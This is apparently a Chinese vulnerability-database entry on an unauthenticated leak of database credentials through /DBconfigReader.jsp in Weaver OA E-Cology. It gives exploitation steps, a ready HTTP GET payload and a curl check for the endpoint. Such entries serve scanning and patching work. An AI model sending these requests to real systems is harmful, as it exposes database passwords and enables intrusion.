---
title: 泛微OA DBconfigReader.jsp 数据库配置泄露
severity: high
product: weaver-oa
versions: E-Cology
ports: 80, 8080
keywords: WEAVER-DBCONFIG-LEAK, info_leak, 无需认证, 国产, oa, 泛微, weaver, DBconfigReader.jsp, weaver-oa
entry: 直接 GET 请求访问 /DBconfigReader.jsp
verified: false
sources: WgpSec AboutSecurity · Vuln/web/weaver-oa/WEAVER-DBCONFIG-LEAK.md
---

## 指纹

- 泛微
- weaver
- DBconfigReader.jsp

## 漏洞描述

泛微OA DBconfigReader.jsp 接口可未授权访问，直接返回数据库连接字符串、用户名、密码等敏感信息。

## 影响版本

- E-Cology

## 前置条件

- 无需认证
- 目标为泛微OA E-Cology，DBconfigReader.jsp 接口可访问

## 利用步骤

1. 直接 GET 请求访问 `/DBconfigReader.jsp`
2. 从响应中提取数据库连接字符串、用户名和密码

## Payload

```http
GET /DBconfigReader.jsp HTTP/1.1
Host: target
```

## 验证方法

响应中包含数据库连接字符串、用户名、密码即确认。

## 指纹确认

```bash
curl -s -o /dev/null -w "%{http_code}" http://target/DBconfigReader.jsp
```

## 参考

- 上游条目：WgpSec AboutSecurity `Vuln/web/weaver-oa/WEAVER-DBCONFIG-LEAK.md`
